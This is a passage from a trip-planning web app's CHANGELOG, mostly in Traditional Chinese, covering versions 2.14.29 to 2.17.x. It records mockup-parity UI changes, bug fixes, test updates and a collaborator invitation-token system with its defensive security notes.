1. GlobalMapPage 加 render 前 3 層 redirect 判斷(有 cached activeTripId / fetch 後有 trip / 沒 trip 才走 empty state),避免 flash UI
2. MapPage 補 trip-picker pill + dropdown(對齊 mockup S20 right titlebar action),click 切 trip → navigate `/trip/:newId/map`

### Changed

- **`/map` GlobalMapPage redirect 邏輯改 render 前 3 層判斷** — `activeTripId`(localStorage cache)→ 立刻 redirect;`trips === null`(loading) → render null 避免 flash;`trips` fetch 完 → 有 trip 拿 `trips[0]` redirect / 沒 trip 走 empty state「+ 建立第一個行程」CTA。
- **MapPage 補 trip-picker pill + dropdown** — `.tp-map-trip-picker` pill 顯示「行程 / trip name / ▾」(對齊 ChatPage `.tp-chat-trip-picker` pattern);click 開 dropdown 列 user trips,選 → `navigate(/trip/:newId/map)` 整頁切 trip context。CSS 複用 ChatPage 既有 pattern 改 `tp-map-*` 命名空間。

## [2.17.4] - 2026-04-29

**「收闔」→「收合」台灣慣用語修正**:`收闔` 不是台灣現代慣用,改「收合」對齊用語規範。涵蓋 `TimelineRail.tsx`(3 處 aria-label / title)、`mockup terracotta-preview-v2.html`(3 處)、test fixture(2 處)、openspec historical archive(2 處)、CHANGELOG 歷史紀錄(1 處)。

### Changed

- 全 repo「收闔」→「收合」共 11 處替換(對齊 memory `feedback_taiwan_traditional_chinese.md`)

## [2.17.3] - 2026-04-29

**行程明細頁 stop card mockup parity**:對照 `terracotta-preview-v2.html` Section 12「Stop Card Redesign — Action Affordances」Variant A 規範與 Section 13「Trip Detail Page Content」截圖,將 collapsed stop row 與 expanded toolbar 全面對齊 mockup。User 拍板:F-001 chat list 模式 / F-008 suggestion pills 等已決議維持 production,本次純 stop card visual + interaction 對齊。

### Changed

- **Collapsed row:stop icon 從 inline 22px 改 48x48 大方框 box** — `secondary` bg + `border-md` + `radius-md` + 24px 內 icon。`data-accent="true"` row 用 `accent-subtle` bg + `accent-bg` border + `accent` icon color。對齊 mockup S12 Variant A 規範
- **Collapsed row:類型 label 從 sub line inline 拉出為 chip eyebrow** — 11px / weight 700 / letter-spacing 0.12em / uppercase / muted(default)/ accent(data-accent),放在景點名上方獨立一行。Sub line 只剩 duration · ★ rating
- **Expanded toolbar 從 body 上方移到底部** — `tp-rail-actions` 加 `margin-top: 12px`、`padding-top: 12px`、`border-top` 視覺分隔 body 內容,JSX 順序改為 「說明 → 地點 → 備註 → toolbar」,對齊 mockup S12 Variant A 「expanded 後底部統一 toolbar」spec
- **Expanded toolbar 排列改 4+2 grouped** — 左 4 常用編輯`[放大|複|移|編]` + spacer(flex:1)+ 右 2 終止/狀態`[刪|收合]`,視覺把「危險」與「狀態切換」與「常用編輯」拉開
- **「放大檢視」從 pill+文字 (106x44) 改 icon-only (44x44)** — 對齊 mockup toolbar 全 icon-only spec,移除 `tp-rail-action-btn` class 與內部 `<span>放大檢視</span>`
- **收合 icon 從 `x-mark` (✕) 改 `minimize` (↘↖)** — `x-mark` 語意是「關閉 modal」過於強烈,實際行為是 expanded → collapsed 切換,minimize 語意精準

### Added

- **`Icon` registry 加 `minimize`** — Material `fullscreen_exit` SVG path,雙斜線往內收

## [2.17.2] - 2026-04-29

**Chat user 訊息時間戳記修復 + sender 名稱**:v2.17.1 修了歷史訊息(透過 mapper)的 `createdAt` 渲染條件,但新送出的訊息有獨立 bug — `setMessages` 用 `timestamp: now`(數字)+ `as unknown as ChatMessage` cast 跳 type check,實際 `ChatMessage` interface 要 `createdAt` ISO string,新訊息永遠拿不到時間戳。本次修復 + 對齊 mockup 新規範,bubble meta 加 sender 名稱(self 顯示 displayName,fallback email local-part)。

### Fixed

- **user 訊息時間戳記永遠 missing** — `ChatPage.tsx:639` 新送出 user message 用 `timestamp: now` 而非 `createdAt: ISO`,`as unknown as ChatMessage` cast 讓 TypeScript 沒抓到。改用 `createdAt: new Date(now).toISOString()`,bubble meta render 條件 `{m.createdAt && !m.pendingRequestId}` 終於對 user 新訊息為真

### Changed

- **bubble meta 加 sender 名稱**:user message 從「14:03」改「Ray · 14:03」(`user.displayName` fallback email local-part fallback「我」),AI message 維持「Tripline AI · 14:02」。對齊新 mockup 規範
- **mockup `terracotta-preview-v2.html` Section 17**:user bubble meta 範例補 sender 名稱「Ray · 14:03」、「Ray · 剛剛」對齊 production 新行為

## [2.17.1] - 2026-04-29

**Chat 頁 mockup parity QA**：對照 `terracotta-preview-v2.html` Section 17 嚴格比對聊天頁,findings 14 條中 P1 + P2 + P3 共 9 條 design fix 全部 close,另發現並修復一個讓 bubble 時間戳記永遠拿不到的 backing data bug。P0 IA 重做(chat list 模式)與 F-008 suggestion pills schema 改動 deferred 給後續 PR。

### Changed

- **聊天 bubble 樣式對齊 mockup `tp-chat-bubble` 規範**:radius `12 12 6 12` → `16 16 4 16`(user)、`12 12 12 6` → `16 16 16 4`(AI);font-size `--font-size-callout` 16px → `--font-size-footnote` 14px;AI bubble bg `--color-background` → `--color-secondary`(對齊 mockup `--tp-secondary`)
- **AI avatar 從 accent terracotta 換深棕主色**:`.tp-chat-avatar.is-ai` bg `--color-accent` → `--color-foreground`、尺寸 32x32 → 40x40,user / AI avatar 終於有色彩區分;dark mode override #0F0B08 跟著 mockup 補
- **Send button 圓角矩形 → 正圓**:52x44 padding 10/18 → 40x40 padding 0 + radius 50%;hover state 加 `--color-accent-deep` 對齊 mockup spec
- **Composer glass spec 對齊 mockup**:padding 12/16 → 12/20、blur 12 → 14、補 `-webkit-backdrop-filter`;compact (≤760px) 走 mockup 10/14 規範
- **Day divider 純文字 center**:移除 hairline `::before/::after` flex 處理,改 `text-align: center` + `font-weight: 600` + `font-variant-numeric: tabular-nums` 對齊 mockup
- **Bubble meta 加 weight 500 + margin-top 4**:`.tp-chat-msg-time` 從 `margin-top: 2` weight default 升到 `margin-top: 4` `font-weight: 500` 對齊 mockup `tp-chat-bubble-meta` 視覺權重
- **Composer placeholder 文案**:「輸入指令(Enter 送出、Shift+Enter 換行)」→「輸入訊息或語音指令…」(對齊 mockup,移除 placeholder 內鍵盤提示這個反 HIG 的做法)
- **Textarea radius 12 → 16** 對齊 mockup `--tp-radius`

### Fixed

- **`RawRequestRow` 型別 vs `/api/requests` API contract 不一致** — interface 用 snake_case (`created_at` / `updated_at` / `trip_id` / `submitted_by` / `processed_by`),實際 API 透過 `_utils.ts:deepCamel()` 回 camelCase,導致 `rowToMessages` mapper 拿到 `row.created_at = undefined`,所有歷史訊息的 `createdAt` 永遠 null,bubble 時間戳記與 day divider 渲染條件 `{m.createdAt && !m.pendingRequestId}` 永不為 true。改 camelCase 後 bubble meta(40 條)+ day divider(3 條)正常 render。

## [2.17.0] - 2026-04-29

**Mockup parity QA followup**：v2 deeper QA 用 `getComputedStyle()` 進實際 DOM 量字級，找到 30 個 finding。修 6 個 capability 共 typography token / SVG icon discipline / map entry-cards desktop visibility / AddStopModal region-filter / TripsList camelCase + 出發日 + 已歸檔 / mobile bottom nav label 字級。

### Changed

- **Typography 全站對齊 mockup `terracotta-preview-v2.html` 規範**：`--font-size-body` 17→16、`--font-size-footnote` 13→14；`.tp-titlebar-title` desktop 24→20、compact 22→18；`.ocean-hero-title` ≥961 32→28、≤960 28→24、base 28→24；`.tp-trip-card-eyebrow` 11→10 + letter-spacing 0.18→0.12em；`.tp-trip-card-title` 17→16 + line-height 1.35 + 2-line clamp；NewTripModal h2 + AddStopModal title font-weight 800→700；mobile bottom nav label weight 500→700 + 鎖 line-height 14
- **TripsListPage trip card meta 加出發日**「{owner} · 7/2 出發」格式（mockup section 16:6906-6909）
- **TripsListPage 加「已歸檔」第 4 顆 filter tab** + empty state「目前沒有已歸檔行程」+「回到全部」reset button（mockup section 16:6890-6894；archived_at schema migration 為 follow-up）
- **AddStopModal「搜尋」tab body 加 region selector chip**（hardcode 5 region：沖繩 / 東京 / 京都 / 首爾 / 台南 + 全部地區）+ filter button + filter sheet placeholder（mockup section 14:6452 / 14:6460）
- **AddStopModal day meta 改全大寫**「DAY 01 · 7/29（三）」格式（mockup section 14:6442）
- **AddStopModal footer counter 改一律顯示**「已選 N 個 · 將加入 ...」即使 N=0（mockup section 14:6518）
- **/map page entry cards horizontal scroll desktop 也 visible** — 拿掉 `.tp-global-map-mobile-stack` 的 `@media (max-width: 1023px)` gate；加 `.tp-map-entry-stack/cards/card` class alias 對齊 mockup naming
- **/map page「全覽 / 我的位置」chips 從 top-left 移到 right-bottom FAB 位置** — mockup 規範「不用 floating top day strip」

### Fixed

- **TripInfo interface stale snake_case bug** — API 透過 `functions/api/_utils.ts` 的 `deepCamel()` 把 SQL `day_count`/`start_date`/`member_count` 轉 camelCase，舊 interface 用 snake_case 導致 runtime 永遠 undefined → trip card eyebrow 缺「· N 天」、meta 缺日期。改 camelCase 對齊實際 response。
- **NewTripModal close button 違反 CLAUDE.md icon 規範** — `.tp-new-form-close` 內部從 UTF-8「✕」字元改 `<Icon name="x-mark" />` SVG sprite reference

### Added

- **Icon registry 補 4 個 icon** — `chevron-down` / `chevron-up` / `filter`（Material funnel）/ `target`（compass-rose）

### OpenSpec

- `openspec/changes/mockup-parity-qa-fixes/` — 6 capability proposal + design + tasks + specs（3 new + 3 modified）
- `.gstack/qa-reports/qa-report-trip-planner-dby-pages-dev-2026-04-28.md` — v2 deeper QA report 含 30 finding + severity matrix + sprint plan

## [2.16.3] - 2026-04-28

**修加景點不自動更新行程 + 清掉 InlineAddPoi dead code**。User 報告：手動加景點後 timeline 沒自動更新（screenshot 顯示舊 InlineAddPoi UI）。

### Fixed

- **加景點到非當前 day 不刷新 timeline** — `TripPage` 的 `tp-entry-updated` listener 之前忽略 `event.detail.dayNum`，永遠 call `refetchCurrentDay`。當 user 加景點到不是 day-strip 當前選中那天時（timeline 同時顯示所有 day），該 day 的 cache 沒被 invalidate → DaySection 仍顯示舊 entries。改：listener 讀 `event.detail.dayNum`，走新增的 `refetchDay(targetDay)`，refetch 對的 day。沒帶 dayNum 的舊 event source 仍 fallback 到 `refetchCurrentDay`。

### Removed

- **InlineAddPoi 跟對應 unit test** — V2.15 (terracotta-mockup-parity-v2) 已用 `<AddStopModal>` 取代 inline `<InlineAddPoi>`，src/ 內無 import (dead code)，但 cached prod build 仍可能包含。直接刪除 component 跟 16 個 unit test 一次清乾淨，下次部署 user 強制 fetch 新 bundle 後就看不到舊 UI。

### Added

- **`useTrip` 新增 `refetchDay(dayNum)` API** — 取代「永遠 refetch currentDay」假設，handle 任意 day 的 cache invalidation + state update。`refetchCurrentDay` 改為 `refetchDay(currentDayNum)` 的 alias。

### Internal

- verify gate: tsc clean / 157 test files / 1330 tests pass (deleted 16 InlineAddPoi tests).

## [2.16.2] - 2026-04-28

**Hotfix dark mode 地圖底圖：carto dark_all → carto light_all**。深色 UI 配深色 tile 對比不足，accent 紅色 polyline + day-color marker 在 dark tile 上不易辨識。改為 Carto Positron light_all（muted 淺色底圖），dark UI chrome 配淺色地圖內容，markers / labels / polylines 對比強。

### Fixed

- **`useLeafletMap.ts` dark mode tile**：`OSM_DARK` (`cartocdn/dark_all`) 改為 `OSM_DARK_UI` (`cartocdn/light_all`)，rename 反映語意（dark UI mode 用的 tile，本身 light）。Light mode 仍用 OSM 標準 tile。Initial mount 跟 dark prop swap 兩個 path 同步更新。
- verify gate: tsc clean / 1346 tests pass。

## [2.16.1] - 2026-04-28

**Hotfix CI failures — GitHub Pages Jekyll build + mobile Playwright matrix 全綠**。修 v2.16.0 之後的 master CI 三個獨立 fail（不影響 Cloudflare Pages production deploy，但擋住自動化驗證信號）。

### Fixed

- **GitHub Pages Jekyll build** — 新增 `_config.yml` 把 `CHANGELOG.md` 加進 `exclude` 清單。Jekyll 3.10 沒有 page-level `render_with_liquid: false`，遇到 v2.14.2 內含的 ``state={{ scrollAnchor: 'entry-${id}' }}`` inline code 會被 Liquid engine 當 template variable 解析失敗。同時排除 `tests/`、`functions/`、`migrations/`、`scripts/`、`openspec/` 等不需要被 publish 為 docs 的目錄。
- **`account-page.spec.js` mobile-chrome / mobile-safari fail** — `getByText('帳號').first()` 抓到 `DesktopSidebar` 隱藏 span（`@media (max-width: 1023px)` 下 `app-shell-sidebar { display: none }`，但 React 仍 render 進 DOM）。給 `AccountPage` 三個 group label div 加 `data-testid={`account-group-label-${group.key}`}`（`application` / `collab` / `account`），spec 改用 `getByTestId(...).toHaveText(...)`，跳脫 DOM 順序判定。
- **`drag-flows.spec.js:82` mobile-safari boundingBox null** — Playwright 的 `boundingBox()` 對 webkit + sticky/transform 容器內的 element 有已知 edge case 偶爾回 null。改先 `scrollIntoViewIfNeeded()` 再用 `el.evaluate(e => e.getBoundingClientRect())` 直接讀 DOM API，跳過 Playwright 內部 box logic。
- verify gate: tsc clean / 1346 unit + integration tests pass / mobile-chrome + mobile-safari e2e 24/24 pass / 0 review findings / 0 cso findings。

## [2.16.0] - 2026-04-28

**Terracotta mockup parity v2 — 5 capability + ABCDE deferred 全處理**。

對齊 `docs/design-sessions/terracotta-preview-v2.html` (7,950 行 / 14 page section / 5 design-token reference) 為 source of truth，跨 5 capability + 17 個 ABCDE deferred follow-up 全 land。OpenSpec change `terracotta-mockup-parity-v2` 完整 spec + design + tasks + 4 份 notes (bottom-nav-ia-decision / e-deferred-decisions / 等)。

### Added

- **`/account` 統一帳號 hub**：profile hero (avatar 64px + name + email + 3 stats) + 3 group settings rows (應用程式 / 共編 & 整合 / 帳號) + 登出 ConfirmModal pattern。新建 `/account/appearance` (主題切換) + `/account/notifications` (即將推出 stub) 兩 sub-route。
  - 新 endpoint `GET /api/account/stats`：`{ tripCount, totalDays, collaboratorCount }` SQL aggregate (lowercase email、含 wildcard '*' 處理、distinct collaborator)，10 個 unit case 驗 fetch flow，7 個 integration case 驗 SQL 結構與 collab dedup 邏輯。
- **Trip-level「加景點」 modal**（`AddStopModal`，取代 day-level inline `InlineAddPoi`）：3-tab pattern (搜尋 / 收藏 / 自訂) + 5 category subtab (為你推薦 / 景點 / 美食 / 住宿 / 購物) + footer counter 「已選 N 個 · 將加入 Day X」 + 自訂 tab 含 inline error 驗證。Trigger 在 TripPage TitleBar，embedded mode (`/trips?selected=`) 也提供同 entry 走 forwardRef handle。
- **5-tab GlobalBottomNav (mobile-bottom-nav adopt)**：聊天 / 行程 / 地圖 / 探索 / 帳號（logged-in）or 登入（guest），對齊 mockup section 02。Active state 含 2px top indicator + accent-subtle 底。「地圖」 tab regex 同時涵蓋 `/map` 與 `/trip/:id/map` 但不誤觸 `/manage/map-xxx`。原 4-tab `BottomNavBar` 標 `@deprecated`。
- **`ActiveTripContext`**：app-level「目前選擇的行程」 single source of truth，跨頁同步 (window storage event) + localStorage 持久化 + provider-外 fallback degraded mode。/trip/:id 進入自動 set，/chat 預設 active trip 對應 thread，/map 預設 pin overview，/explore region 預設對應 country (JP→沖繩 / KR→首爾 / TW→台北)，補償 5-tab IA 失去 trip-scoped 高效。
- **TimelineRail 補強**：toolbar 加「編輯備註」鉛筆 icon button → focus note textarea (取代 implicit click-to-edit)；`window.confirm` delete → ConfirmModal pattern (alertdialog + destructive variant + Esc/backdrop close)；grip handle desktop hover-only (`@media (hover: hover) and (pointer: fine)`)，touch device + keyboard focus 永遠可見保 a11y。
- **TimelineRail TravelPill**：兩 entry 之間 conditional render `tp-travel-pill`「N 分 · 描述」 (依 entry.travel = { type, desc, min })。type → icon map (car / walking / train / bus / plane / fallback car)。
- **TripPage TitleBar ghost button text label**：「加景點 / 建議 / 共編 / 下載」 desktop ≥1024px icon + text，tablet 760-1023px icon-only，mobile ≤760px hide 走 OverflowMenu。
- **TripsListPage filter + sort + search + owner avatar**：filter subtab (全部 / 我的 / 共編 with count) + sort dropdown (最新編輯 / 出發日近 / 名稱 A-Z) + search expanding bar (button → input + result count) + owner avatar (28x28 圓形 initial)「由你建立 / owner email」。Card eyebrow 中文化「日本 · 5 天」。
- **ChatPage day divider + AI avatar + bubble timestamp prefix**：跨日訊息間 inject `tp-chat-day-divider` (YYYY/MM/DD（週X）)；assistant bubble 加 32x32「AI」 avatar (左側) + timestamp prefix「Tripline AI · 」；TitleBar title 從固定「聊天」→ 當前 trip.name；送出 button text → icon-only。
- **ExplorePage POI cover + region + 5 subtab + heart save**：對齊 mockup section 18。Card top 16:9 cover (data-tone 1-8 gradient placeholder) + 右上 heart icon button (toggle saved) + body 內 ★ rating + accent border hover lift transition (`translateY(-2px)`)。Region selector pill (default 用 active trip's countries) + 5 category subtab (為你推薦 / 景點 / 美食 / 住宿 / 購物，client-side regex filter)。Element 順序對齊 mockup section 18 (region pill → search bar → subtab → grid)，placeholder「搜尋景點、餐廳、住宿…」，grid desktop 3-col / mobile 2-col。
- **NewTripModal 多目的地 sortable + popular/recent chips + day quota stepper**：destination 改 `@dnd-kit/sortable` rows (grip + 編號 + name + region + remove)，title「新增行程」，date mode tabs label「固定日期 / 大概時間」，多 dest 顯示「行程跨 N 個目的地 · 順序決定地圖 polyline 串接方向」 helper。新加「熱門目的地」6 個 chip + 「最近搜尋」localStorage 5 個（selectPoi push）。多 dest + total days > 0 顯示「分配天數」 stepper (evenly split + remainder 前段累加)，submit 時 sum === total 才 append「目的地天數分配：沖繩 3 天 / 京都 2 天」 到 description 給 AI consume。
- **DaySection day title 概念 + migration 0042**：`trip_days.title TEXT` column (nullable)，3-tier fallback (title || area || `Day N`)。`Day` + `DaySummary` types 加 title field，`useTrip` mapDayResponse + `_merge.ts` assembleDay surface title，audit rollback ALLOWED_COLUMNS 加 title。Day title 編輯 UI (PATCH /api/trips/:id/days/:num) 為 follow-up。
- **DayNav 對齊 mockup section 11**：今天 day eyebrow 加「· 今天」 suffix (取代獨立 TODAY pill)；拿掉 `dn-dow` 週幾英文 extra row；`.dn-area` max-width 80→120px 給「美瑛拼布之路」 4-5 字 area 完整空間。
- **DesktopSidebar dark theme**：bg → `var(--color-foreground)` 深棕，inactive item rgba(255,251,245,0.6) muted-light，active item bg `var(--color-accent)` + 文字 `var(--color-accent-foreground)`，font-weight 600 全 item，name truncation `name.length > 10 ? slice(0,10)+'…'`。Logged-in 顯示「帳號」 nav item (link `/account`)；logged-out 顯示「登入」。
- **TripPage offline + load error AlertPanel**：新建 `<AlertPanel>` (variant: error / warning / info + actionLabel + onAction + onDismiss + role=alert/status)，TripPage offline 時 main 上方 render persistent warning banner，load error 改 AlertPanel + retry action (取代既有 generic 「行程不存在」 fallback)。
- **MapFabs 圖層 + 定位**：MapPage 右下 FAB stack 兩 button — 「圖層」 popover (街道 OSM / 衛星 Esri World Imagery / 地形 OpenTopoMap，swap Leaflet tile layer) + 「定位」 (`navigator.geolocation` → `flyTo` 14 zoom + L.circleMarker user pin)。MapDayTab active 改 per-day color underline (inline `--day-color` CSS var)。
- **icon SVG sweep**：8 個 emoji（🗑 ✕ ⛶ ⎘ ⇅ 🔍 ❤ ✓）→ `<Icon>` SVG sprite (Material Symbols Rounded style)，新增 trash / maximize / arrows-vertical / copy / check / send / heart / pencil / layers 9 個 sprite。Source-grep contract test (`tests/unit/no-emoji-icons.test.ts`) 防 regression。
- **20 個 unit + 2 個 E2E + 1 個 integration test suite (新增)**：alert-panel / no-emoji-icons / chat-page-day-divider / chat-page-ai-avatar / day-section-title / day-nav-eyebrow / desktop-sidebar-visual / new-trip-modal-multidest / explore-page (+7 case) / trips-list-page (+5 case) / account-page / trip-page-titlebar-actions / timeline-rail-toolbar-pencil / travel-pill / add-stop-modal / map-fabs / global-bottom-nav-5tab / active-trip-context；E2E `account-page.spec.js` + `add-stop-modal.spec.js`；API `account-stats.integration.test.ts`。

### Changed

- **「儲存池」→「我的收藏」 全 codebase rename**：「儲存池」非台灣慣用語，rename 跨 ExplorePage / LoginPage / SignupPage / `api.ts` comment / unit test / e2e api-mocks fixture / openspec design.md / spec.md / tasks.md。對齊 mockup line 7294「我的收藏」 命名。
- **ExplorePage UI 重組對齊 mockup section 18**：拿掉「搜尋 / 我的收藏」 tab pair (mockup 無 tab 結構)，改用 TitleBar action button toggle 兩 view (search view title「探索」 + 「我的收藏」 button；saved view title「我的收藏」 + 返回探索 back button)。
- **TripPage / GlobalMapPage / ChatPage active trip 統一**：原各頁 `lsGet/lsSet LS_KEY_TRIP_PREF` 散用 → 統一改用 `useActiveTrip()` hook，跨 tab + 跨頁同步。

### For contributors

- **OpenSpec change `terracotta-mockup-parity-v2`**：5 capability spec (icon-svg-sweep / account-hub-page / add-stop-modal / ui-parity-polish / mobile-bottom-nav) + design.md (含 14 page section audit ~46 missing / 42 inconsistent / 11 extra finding) + tasks.md 全 task 標 done/deferred 含原因 + 4 份 notes (bottom-nav-ia-decision / e-deferred-decisions / etc)。
- **`feedback_mockup_source_of_truth.md` memory**：mockup 是 source of truth 不挑戰；提供 implementation option 時 A 永遠是 mockup-aligned 那個且為 recommended，B/C 才是 deviation。
- **`docs/parity-v2-release` doc-release branch + VERSION 2.15.0 → 2.16.0**：covers PR #387 (terracotta-mockup-parity-v2) + PR #388 (E1 follow-up: account-stats integration test)。
- BottomNavBar (4-tab) 標 `@deprecated`，全 page 統一改用 GlobalBottomNav (5-tab)。File 暫保留為下個 cleanup PR。
- InlineAddPoi 標 `@deprecated`，DaySection 不再 import 渲染。File 暫保留為下個 cleanup PR。

## [2.15.0] - 2026-04-28

**Ideas drag-to-itinerary — drag UX primitives + batch endpoint + design polish**。

OpenSpec change `ideas-drag-to-itinerary` 38/42 task 完成（4 個剩 manual ops gate）。
帶來行程編輯的 drag-and-drop 基礎：Ideas 拖到 Day → entry，Timeline 內拖動重排走
單次 batch transaction，drag 完成後 5 秒 undo toast 可 revert，鍵盤使用者可用
Space/Arrow/Enter/Esc 操作並聽到中文螢幕閱讀器播報。順手把 design-review 的
10 個 finding（5 HIGH / 2 MEDIUM / 3 POLISH）一次清掉：H1 字級、44px 觸控目標、
Chat 亂碼安全渲染、user message `\n` 換行、Explore landing chip 建議、
DragOverlay 抬起感視覺、disabled button 視覺對比。

### Added

- **PATCH /api/trips/:id/entries/batch endpoint** — D1 atomic batch transaction
  取代 N+1 PATCH，drag-drop reorder 結束後一次送 N entries 的 sort_order /
  day_id / time。4 層 atomic gate：requireAuth → hasPermission(tripId) →
  per-id ownership pre-check via JOIN trip_days → cross-trip day_id move
  pre-check。8 integration cases 全 pass。
- **Drag UI primitives**：
  - `src/lib/drag-strategy.ts` smart placement + 衝突偵測（純函式）
  - `src/lib/drag-announcements.ts` 中文 onDragStart/Over/End/Cancel announcements
  - `src/lib/demote-strategy.ts` API orchestration (DELETE entry → PATCH idea)
  - `src/hooks/useDragDrop.ts` PointerSensor + TouchSensor (200ms long-press) +
    KeyboardSensor wrap
- **Drag UI components**：
  - `ConflictModal` 時段衝突解決（換位置 / 併排 / 取消）
  - `UndoToast` 5 秒 revert window with reset key + role=status aria-live
  - `DroppableIdeasSection` + `IDEAS_SECTION_DROP_ID` 常數供 V2 cross-component
    drag wiring
  - `DemoteConfirmModal` destructive 確認 (時段資訊會清除)
- **TimelineRail drag reorder via batch endpoint** — handleDragEnd 從 N+1 PATCH
  改用 PATCH /entries/batch；optimistic order override 失敗時 revert；DndContext
  套中文 announcements。
- **IdeasTabContent UndoToast wiring + ConflictModal 換位置/併排 scenarios** —
  commitPromote 後 setLastPromote → 5 秒 toast → click undo 觸發 DELETE entry
  + PATCH idea promotedToEntryId=null + reload。
- **DragOverlay polish (F7 design-review)** — `.tp-idea-card-overlay` 加
  `transform: scale(0.95) rotate(2deg)` + `box-shadow: 0 12px 32px ...` +
  `dropAnimation={null}`，並 `prefers-reduced-motion` override。
- **Explore landing empty state (F6 design-review)** — `.explore-landing-empty`
  card 加 5 個 chip 建議（沖繩美麗海水族館 / 首里城 / 國際通 / 古宇利大橋 /
  美國村），click 自動填欄 + 跑 search；refactor extract `runSearch(q)` 讓 form
  submit 跟 chip click 共用。
- **Chat mojibake safe-render (F7 design-review)** — `isGarbledMessage` helper
  detect U+FFFD / 連續 3+ Latin Extended / C1 控制字元，render 前 bail out 顯示
  「⚠ 訊息含編碼錯誤，無法顯示」placeholder，避免 raw bytes 破壞 trust signal。
- **Playwright drag-flows E2E** — `tests/e2e/drag-flows.spec.js` 5 cases pass on
  chromium：grip a11y label / cross-day ⎘⇅ popover / mobile touch target ≥32px /
  keyboard focus + Space + Esc / aria-live region attached。

### Changed

- **TitleBar H1 字級提升 (F1 design-review)** — desktop 20→24px / mobile 18→22px，
  讓 trip 標題視覺權重更接近 H2 (32px) Day name，緩解 hierarchy 倒置（完整 H1↔H2
  semantic swap 留 ENG follow-up）。
- **44px 觸控目標 (F2 design-review)** — ThemeToggle 三段切換 button (32→44px) +
  TimelineRail `.ocean-rail-grip` (32→var(--spacing-tap-min)) +
  `.tp-titlebar-back` (36→var(--spacing-tap-min))。
- **Disabled 送出 button 視覺對比 (F9 design-review)** — `.tp-chat-send:disabled`
  從只 opacity:0.5 改用 secondary cream 背景 + muted brown 文字 + opacity:0.6 +
  cursor:not-allowed。
- **Chat user message `\n` literal 換行 (F8 design-review)** — render 時
  `replace(/\\n/g, '\n')` 配合既有 `white-space: pre-wrap` 顯示為實際換行。
- **TimelineRail / IdeasTabContent DndContext zh-TW announcements (Section 5)** —
  套 `accessibility={TP_DRAG_ACCESSIBILITY}` 讓螢幕閱讀器收到中文播報。

### Fixed

- **F4 false positive verified-no-fix** — Alert ⚠ 確認已用 `<Icon name="warning" />`
  inline SVG（之前 thumbnail 縮圖看起來像 emoji）。
- **F3 / F5 / F10 false positive verified-no-fix** — Times serif + pure black 只在
  HTML/HEAD/META invisible elements；map sidebar 實際 240px 跟其他 page 一致。

## [2.14.30] - 2026-04-27

**V2 共編分享信完整實作 — invitation token 系統 + 4 endpoint + InvitePage**。

行程擁有者現在可以邀請任何 email 共編行程：對方收到含一次性 token 的 invitation 信，
點 link 後依是否已註冊走「登入並加入」或「註冊並加入」流程，user.email 必須 match
invitation 才能 accept（防 phishing token forwarding）。CollabSheet 新增「待接受邀請」
section 顯示 pending list + 撤銷按鈕。

### Added
- **新表 `trip_invitations`**（migration 0040）— token_hash PK（HMAC-SHA256 of raw token，不存 raw）+ trip_id/invited_by FK + 7 天 expires_at + accepted_at/by lifecycle 欄位。
- **Migration 0041 schema 強化** — partial UNIQUE INDEX `(trip_id, invited_email) WHERE accepted_at IS NULL` 防同 (trip,email) 累積無限 pending；invited_by `ON DELETE SET NULL` 保留邀請者刪除後的 audit trail。
- **Email template `tripInvitation`** — 兩個分支文案（已註冊「登入並加入」/ 未註冊「註冊並加入」）+ 7 天 TTL 提示 + anti-phish footer 顯示 inviterEmail。
- **Endpoints**：`GET /api/invitations?token=xxx`（公開預覽）/ `?tripId=xxx`（owner 列 pending）/ `POST /api/invitations/accept` / `POST /api/invitations/revoke`。
- **InvitePage**（`/invite?token=xxx`）— 4 種 UI state：loading / error 含「請聯絡邀請者重寄」/ logged-in match → 接受按鈕 / mismatch → 顯示「此邀請不屬於你」/ anonymous → 兩個 CTA（註冊 + 登入）。
- **LoginPage / SignupPage 接 `?invitation=xxx`** — 登入/註冊成功後自動 accept invitation → redirect `/trips?selected=:tripId`。
- **CollabSheet「待接受邀請」 section** — 顯示 invitedEmail + 剩餘天數 / 已過期 badge + 「撤銷」按鈕。
- **`tryAcceptInvitation` 共用 helper** — 被 `/accept` endpoint 與 signup 共用，atomic batch INSERT trip_permissions + UPDATE accepted_at（含 race guard `WHERE accepted_at IS NULL`）。

### Changed
- **`POST /api/permissions` 兩條分支**：邀請 email 已註冊 → INSERT trip_permissions + 寄通知信；未註冊 → 產 invitation token + INSERT trip_invitations + 寄含 signup link 的邀請信。Email best-effort（失敗不擋業務流程）。
- **`POST /api/oauth/signup` 接 `invitationToken`** — 註冊成功後自動 accept invitation；失敗 graceful（response 含 `invitationError` 但 signup 仍成功）。

### Removed
- **`permissions.ts` Cloudflare Access 死代碼**（V2-P6 cutover 後 CF Access 已拆，~70 行 `addEmailToAccessPolicy` 等函式移除，DELETE handler 同步清理）。

### Fixed
- **/review specialist findings** — race condition guard（accept UPDATE 加 `accepted_at IS NULL` WHERE）/ role enum validation（`POST /permissions` 拒非 member|admin）/ CollabSheet 409 toast 改讀 server message（區分「已有權限」vs「pending 邀請」）/ revoke endpoint error code 改 `INVITATION_*` namespace。
- **/simplify findings** — 抽 `sendInvitationEmailBestEffort` helper 去 25 行 copy-paste / GET pending 加 `LIMIT 100` 防大 payload / `SELECT *` 改指定欄位。

### Tests
- 新增 ~70 test cases（migration schema × 2、template、4 endpoint × ~10、InvitePage、Login/Signup invitation、CollabSheet pending）。
- 1080 unit + 582 API test 全綠。

### Security
- HMAC-SHA256 token（256-bit entropy）+ DB 存 hash 不存 raw → DB dump 無法反查 token。
- Email match check 防 token 轉寄（user.email !== invited_email → 403）。
- partial UNIQUE 防同 (trip,email) pending 累積。
- Audit log on accept / revoke / permission_added / invitation_sent。
- `/cso --diff` 通過 8/10 confidence gate，無 critical findings。

verify gate: tsc clean / 1662 tests pass / /simplify + /tp-code-verify + /review (5 specialists) + /cso --diff 全過。

## [2.14.29] - 2026-04-27

**PR-VV: mobile bottom-nav scroll-direction-aware auto-hide（QA round 28）**。

### Added
- **Bottom-nav 向下捲消失、向上捲顯示** (iOS Safari pattern)。AppShell 加 scroll listener on `.app-shell-main`，detect direction → toggle `data-hidden` attr → CSS `transform: translateY(100%)` slide animation。
- 8px threshold 避免抖動，60px top buffer 避免最頂端就 hide。
- `passive: true` listener (RBP-26 規定)。

### Changed
- **Bottom-nav grid row → fixed overlay** — 原 sticky in grid row 結構無法 transform-hide（row 仍佔空間），改 `position: fixed` 才能 slide 完全離場。
- Main pane 加 `padding-bottom: var(--nav-height-mobile, 88px)` reserve space 避免 content 被遮。

### Tests
- `app-shell-snapshot.test.tsx` snapshot 更新（多 `data-hidden="false"` attr）。

